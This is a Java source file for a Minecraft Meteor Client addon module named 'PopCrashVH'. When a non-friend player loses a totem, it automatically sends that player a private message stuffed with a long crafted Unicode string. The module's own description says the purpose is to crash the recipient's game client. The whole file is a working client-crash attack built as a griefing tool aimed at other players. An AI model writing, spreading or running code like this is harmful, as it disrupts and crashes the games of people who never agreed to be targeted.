package com.simple.addon.modules.venomhack;

import com.simple.addon.Simple;
import com.simple.addon.events.venomhack.TotemPopEvent;
import com.simple.addon.utils.venomhack.players.Friends;
import meteordevelopment.meteorclient.systems.modules.Module;
import meteordevelopment.orbit.EventHandler;
import net.minecraft.entity.Entity;
import net.minecraft.entity.player.PlayerEntity;

public class PopCrashVH extends Module {
   public PopCrashVH() {
      super(Simple.cat, "PopCrashVH", "Sends uni code in a msg when someone pops to crash them");
   }

   @EventHandler
   private void onPop(TotemPopEvent event) {
      if (event.getPops() <= 1) {
         Entity var3 = event.getEntity();
         if (var3 instanceof PlayerEntity player) {
            if (!Friends.isFriend(player)) {
               mc.player
                  .sendCommand(
                     "msg "
                        + player.getEntityName()
                        + " āȁ́Ёԁ\u0601܁ࠁँਁଁก༁ခᄁሁጁᐁᔁᘁᜁ᠁ᤁᨁᬁᰁᴁḁἁ ℁∁⌁␁━✁⠁⤁⨁⬁Ⰱⴁ⸁⼁、\u3101㈁㌁㐁㔁㘁㜁㠁㤁㨁㬁㰁㴁㸁㼁䀁䄁䈁䌁䐁䔁䘁䜁䠁䤁䨁䬁䰁䴁丁企倁儁刁匁吁唁嘁圁堁夁威嬁封崁币弁态愁戁持搁攁昁朁栁椁樁欁氁洁渁漁瀁焁爁猁琁甁瘁省码礁稁笁簁紁縁缁老脁舁茁萁蔁蘁蜁蠁褁訁"
                  );
            }
         }
      }
   }
}
